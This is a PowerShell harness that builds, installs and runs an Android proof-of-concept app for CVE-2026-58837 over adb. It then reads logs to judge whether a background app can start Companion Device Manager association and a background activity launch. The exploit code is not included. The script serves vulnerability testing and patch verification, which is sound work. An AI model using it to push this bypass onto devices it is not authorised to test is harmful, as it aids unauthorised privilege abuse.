[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)]
    [string]$Serial,

    [ValidateSet("background", "foreground")]
    [string]$Mode = "background",

    [ValidateSet("observe", "vulnerable", "patched")]
    [string]$Expected = "observe",

    [string]$ResultsDirectory,

    [switch]$SkipBuild,

    [switch]$SkipInstall
)

$ErrorActionPreference = "Stop"

$root = Split-Path -Parent $MyInvocation.MyCommand.Path
$androidRoot = Join-Path $root "android"
$prebuiltApk = Join-Path $root "artifacts\CVE-2026-58837-lab.apk"
$packageName = "poc.cve58837"
$activityName = "$packageName/.MainActivity"
$cdmPackage = "com.android.companiondevicemanager"

if ([string]::IsNullOrWhiteSpace($ResultsDirectory)) {
    $ResultsDirectory = Join-Path $root "results-$Mode"
} elseif (-not [System.IO.Path]::IsPathRooted($ResultsDirectory)) {
    $ResultsDirectory = Join-Path $root $ResultsDirectory
}

New-Item -ItemType Directory -Path $ResultsDirectory -Force | Out-Null

$adbCommand = Get-Command adb -ErrorAction Stop

function Invoke-AdbText {
    param([Parameter(Mandatory = $true)][string[]]$Arguments)

    $output = & $adbCommand.Source -s $Serial @Arguments 2>&1
    if ($LASTEXITCODE -ne 0) {
        throw "adb failed ($LASTEXITCODE): adb -s $Serial $($Arguments -join ' ')`n$($output -join "`n")"
    }
    return ($output -join "`n")
}

& $adbCommand.Source -s $Serial wait-for-device
if ($LASTEXITCODE -ne 0) {
    throw "Unable to connect to $Serial"
}

if (-not $SkipBuild) {
    if (-not $env:ANDROID_HOME) {
        $defaultSdk = Join-Path $env:LOCALAPPDATA "Android\Sdk"
        if (Test-Path -LiteralPath $defaultSdk) {
            $env:ANDROID_HOME = $defaultSdk
        }
    }

    if (-not $env:JAVA_HOME) {
        $androidStudioJbr = "C:\Program Files\Android\Android Studio\jbr"
        if (Test-Path -LiteralPath (Join-Path $androidStudioJbr "bin\java.exe")) {
            $env:JAVA_HOME = $androidStudioJbr
        }
    }

    Push-Location $androidRoot
    try {
        & .\gradlew.bat :app:assembleDebug
        if ($LASTEXITCODE -ne 0) {
            throw "Gradle build failed with exit code $LASTEXITCODE"
        }
    } finally {
        Pop-Location
    }

    $apkPath = Join-Path $androidRoot "app\build\outputs\apk\debug\app-debug.apk"
} else {
    $apkPath = $prebuiltApk
}

if (-not (Test-Path -LiteralPath $apkPath)) {
    throw "APK not found: $apkPath"
}

if (-not $SkipInstall) {
    $installOutput = Invoke-AdbText @("install", "-r", $apkPath)
    Set-Content -LiteralPath (Join-Path $ResultsDirectory "install.txt") -Value $installOutput
}

Invoke-AdbText @("shell", "am", "force-stop", $packageName) | Out-Null
Invoke-AdbText @("shell", "am", "force-stop", $cdmPackage) | Out-Null
Invoke-AdbText @("logcat", "-c") | Out-Null

$backgroundValue = if ($Mode -eq "background") { "true" } else { "false" }
$startOutput = Invoke-AdbText @(
    "shell", "am", "start", "-n", $activityName,
    "--ez", "auto", "true",
    "--ez", "background", $backgroundValue
)
Set-Content -LiteralPath (Join-Path $ResultsDirectory "am-start.txt") -Value $startOutput

Start-Sleep -Seconds 8

$logcat = Invoke-AdbText @("logcat", "-d")
$activities = Invoke-AdbText @("shell", "dumpsys", "activity", "activities")
$properties = Invoke-AdbText @("shell", "getprop")

Set-Content -LiteralPath (Join-Path $ResultsDirectory "logcat.txt") -Value $logcat
Set-Content -LiteralPath (Join-Path $ResultsDirectory "activities.txt") -Value $activities
Set-Content -LiteralPath (Join-Path $ResultsDirectory "getprop.txt") -Value $properties

$importanceMatch = [regex]::Match($logcat, "TRIGGER_ASSOCIATE importance=(\d+)")
$importance = if ($importanceMatch.Success) { [int]$importanceMatch.Groups[1].Value } else { $null }
$movedToBackground = $logcat -match "MOVED_TO_BACKGROUND result=true"
$securityBlocked = $logcat -match "Caller must be in foreground to associate"
$callbackReceived = $logcat -match "CALLBACK_PENDING received=true"
$intentSenderStarted = $logcat -match "INTENT_SENDER_STARTED success=true"
$balAllowlisted = $logcat -match "BAL_ALLOW_ALLOWLISTED_UID"
$topCdmActivity = $activities -match "topResumedActivity=.*CompanionAssociationActivity"

$release = (Invoke-AdbText @("shell", "getprop", "ro.build.version.release")).Trim()
$sdk = (Invoke-AdbText @("shell", "getprop", "ro.build.version.sdk")).Trim()
$spl = (Invoke-AdbText @("shell", "getprop", "ro.build.version.security_patch")).Trim()
$fingerprint = (Invoke-AdbText @("shell", "getprop", "ro.build.fingerprint")).Trim()

$summary = [ordered]@{
    cve = "CVE-2026-58837"
    serial = $Serial
    mode = $Mode
    expected = $Expected
    androidRelease = $release
    apiLevel = $sdk
    securityPatch = $spl
    fingerprint = $fingerprint
    processImportanceAtCall = $importance
    movedToBackground = $movedToBackground
    securityException = $securityBlocked
    callbackPendingReceived = $callbackReceived
    intentSenderStarted = $intentSenderStarted
    balAllowlistedUid = $balAllowlisted
    companionAssociationActivityTopResumed = $topCdmActivity
}

$passed = $true
if ($Expected -ne "observe") {
    if ($Mode -eq "foreground") {
        $passed = ($importance -eq 100) -and $callbackReceived -and
                $intentSenderStarted -and $topCdmActivity
    } elseif ($Expected -eq "vulnerable") {
        $passed = $movedToBackground -and ($importance -eq 400) -and
                $callbackReceived -and $intentSenderStarted -and
                $balAllowlisted -and $topCdmActivity
    } else {
        $passed = $movedToBackground -and ($importance -eq 400) -and
                $securityBlocked -and (-not $callbackReceived) -and
                (-not $intentSenderStarted) -and (-not $topCdmActivity)
    }
}

$summary.passed = $passed
$summary | ConvertTo-Json -Depth 4 | Set-Content -LiteralPath (
    Join-Path $ResultsDirectory "summary.json")

$logcat -split "`r?`n" |
    Where-Object {
        $_ -match "CVE58837|CompanionAssociationActivity|BAL_ALLOW|Caller must be in foreground"
    } |
    Set-Content -LiteralPath (Join-Path $ResultsDirectory "summary.txt")

Write-Host ""
Write-Host "CVE-2026-58837 CDM Path A result"
Write-Host "  mode:                  $Mode"
Write-Host "  Android/API:           $release / $sdk"
Write-Host "  security patch:        $spl"
Write-Host "  process importance:    $importance"
Write-Host "  security exception:    $securityBlocked"
Write-Host "  callback received:     $callbackReceived"
Write-Host "  IntentSender started:  $intentSenderStarted"
Write-Host "  BAL allowlisted UID:   $balAllowlisted"
Write-Host "  CDM top-resumed:       $topCdmActivity"
Write-Host "  expected result pass:  $passed"
Write-Host "  evidence:              $ResultsDirectory"

if (-not $passed) {
    exit 2
}

